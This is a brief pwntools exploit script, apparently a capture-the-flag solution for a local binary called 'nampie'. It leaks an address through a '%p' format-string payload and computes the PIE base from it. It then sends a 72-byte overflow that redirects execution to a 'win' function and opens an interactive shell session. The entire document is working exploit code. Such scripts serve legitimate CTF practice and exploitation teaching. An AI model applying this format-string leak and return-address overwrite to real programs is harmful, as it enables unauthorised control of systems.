#!/usr/bin/env python3

from pwn import *

exe = ELF("./nampie")

context.binary = exe

def main():
    r = process([exe.path])

    # good luck pwning :)
    offset = 72
    
    payload1 = b"%p"
    r.sendlineafter(b'> ', payload1)

    r.recvuntil(b'feature\n')
    main_addr = int(r.recvline().strip(), 16)
    exe.address = main_addr - exe.symbols["main"] # Change the base address

    payload2 = b'A' * offset + p64(exe.symbols["win"])
    r.sendlineafter(b'> ', payload2) 
    r.interactive()


if __name__ == "__main__":
    main()
